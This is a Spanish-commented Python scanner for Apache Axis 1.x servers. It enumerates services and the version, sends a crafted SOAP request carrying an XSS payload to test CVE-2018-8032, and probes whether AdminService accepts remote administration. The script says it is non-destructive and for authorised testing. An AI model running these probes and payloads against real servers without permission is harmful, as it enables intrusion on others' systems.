#!/usr/bin/env python3
"""Comprueba Apache Axis 1.x: version, servicios, CVE-2018-8032 (XSS) y acceso a AdminService.

No despliega ni modifica nada. Usar solo con autorizacion.
  python3 axis_check.py http://ctf.com/01disd/services/AdminService
  python3 axis_check.py URL --proxy http://127.0.0.1:8080
"""
import argparse, html, re, ssl, sys, time
import urllib.error, urllib.request
from pathlib import Path
from urllib.parse import urlsplit

SOAP = "http://schemas.xmlsoap.org/soap/envelope/"
XSS = f'''<soapenv:Envelope xmlns:soapenv="{SOAP}"
  xmlns:axis="http://axis.apache.org&quot;&gt;&lt;script xmlns=&quot;http://www.w3.org/1999/xhtml&quot;&gt;alert(document.domain)&lt;/script&gt;">
  <soapenv:Body>
    <axis:getVersion soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"/>
  </soapenv:Body>
</soapenv:Envelope>'''
ADMIN = (f'<soapenv:Envelope xmlns:soapenv="{SOAP}"><soapenv:Body>'
         '<m:list xmlns:m="AdminService"/></soapenv:Body></soapenv:Envelope>')
RAW = '"><script xmlns="http://www.w3.org/1999/xhtml">alert(document.domain)</script>'
SOAP_H = {"Content-Type": "text/xml;charset=UTF-8", "SOAPAction": '""'}
ACTION_H = {"Content-Type": "text/plain; action=x"}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None  # no salir nunca del host indicado


class Client:
    def __init__(self, proxy, timeout, out):
        ctx = ssl._create_unverified_context()
        self.op = urllib.request.build_opener(
            NoRedirect, urllib.request.HTTPSHandler(context=ctx),
            urllib.request.ProxyHandler({"http": proxy, "https": proxy} if proxy else {}))
        self.timeout, self.out = timeout, out

    def send(self, name, url, body=None, headers=None):
        """Devuelve (codigo, texto) y guarda la evidencia. Codigo 0 = error de red."""
        req = urllib.request.Request(url, data=body.encode() if body else None,
                                     headers={"User-Agent": "axis-check", **(headers or {})})
        try:
            try:
                r = self.op.open(req, timeout=self.timeout)
            except urllib.error.HTTPError as e:
                r = e
            with r:
                code, hdr, text = r.status, str(r.headers), r.read(2_000_000).decode("utf-8", "replace")
        except OSError as e:
            code, hdr, text = 0, "", f"ERROR: {e}"
        sent = "".join(f"{k}: {v}\n" for k, v in (headers or {}).items())
        (self.out / f"{name}.txt").write_text(
            f"{req.get_method()} {url}\n{sent}\n{body or ''}\n\n===== RESPUESTA {code} =====\n{hdr}\n{text}")
        return code, text


def base_url(url):
    p = urlsplit(url if "://" in url else "http://" + url)
    if p.scheme not in ("http", "https") or not p.hostname:
        sys.exit("URL no valida")
    path = p.path.rstrip("/")
    m = re.match(r"(.*?/services)(?:/|$)", path)
    return f"{p.scheme}://{p.netloc}" + (m.group(1) if m else path + "/services")


def fault(text):
    m = re.search(r"<faultstring[^>]*>(.*?)</faultstring>", text, re.S)
    return html.unescape(m.group(1)).strip()[:200] if m else ""


def check_xss(code, text):
    if RAW in text:
        return "VULNERABLE", "script reflejado sin escapar; confirma la ejecucion en navegador"
    if code == 200 and "getVersionResponse" in text and "&lt;script" in text:
        return "NO VULNERABLE", "el namespace vuelve escapado"
    return "NO CONCLUYENTE", f"HTTP {code} {fault(text) or text[:120]!r}"


def check_admin(code, text):
    if "Remote administrator access is not allowed" in text:
        return "BLOQUEADO", "administracion remota deshabilitada"
    if "Unable to process the message" in text:
        return "ACCESIBLE", "paso el control de acceso: posible RCE. No despliegues nada sin permiso"
    return "NO CONCLUYENTE", f"HTTP {code} {fault(text) or text[:120]!r}"


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", help="cualquier URL de Axis, p. ej. http://host/01disd/services/AdminService")
    ap.add_argument("--proxy", help="p. ej. http://127.0.0.1:8080 (Burp)")
    ap.add_argument("--timeout", type=float, default=10)
    ap.add_argument("--out", help="carpeta de evidencias")
    a = ap.parse_args()
    base = base_url(a.url)
    out = Path(a.out or f"evidencias_{urlsplit(base).hostname}_{time.strftime('%Y%m%d_%H%M%S')}")
    out.mkdir(parents=True, exist_ok=True)
    c = Client(a.proxy, a.timeout, out)
    rows = []

    def report(name, state, detail):
        rows.append(f"[{state}] {name}: {detail}")
        print(rows[-1], flush=True)

    print(f"Base: {base}\n")
    code, listing = c.send("1_servicios", base)
    if code == 0:
        sys.exit(f"Sin conexion: {listing}")
    names = sorted(set(re.findall(r"services/([\w.\-]+)\?wsdl", listing, re.I)))
    report("Servicios", "INFO", ", ".join(names) or f"sin listado (HTTP {code})")

    _, wsdl = c.send("2_admin_wsdl", base + "/AdminService?wsdl")
    _, ver = c.send("3_version", base + "/Version?method=getVersion")
    m = re.search(r"Apache Axis version:\s*([^\s<]+)", ver + wsdl)
    report("Version", "INFO", f"Axis {m.group(1)}" if m else "no identificada")
    if "wsdl:definitions" in wsdl:
        loc = re.search(r'address location="([^"]+)"', wsdl)
        report("WSDL AdminService", "EXPUESTO", loc.group(1) if loc else "sin location")

    report("CVE-2018-8032", *check_xss(*c.send("4_xss", base + "/Version", XSS, SOAP_H)))
    report("CVE-2018-8032 sin SOAPAction", *check_xss(*c.send("5_xss_action", base + "/Version", XSS, ACTION_H)))
    report("AdminService remoto", *check_admin(*c.send("6_admin", base + "/AdminService", ADMIN, SOAP_H)))

    (out / "resumen.txt").write_text(f"Base: {base}\n" + "\n".join(rows) + "\n")
    print(f"\nEvidencias: {out.resolve()}")


if __name__ == "__main__":
    main()
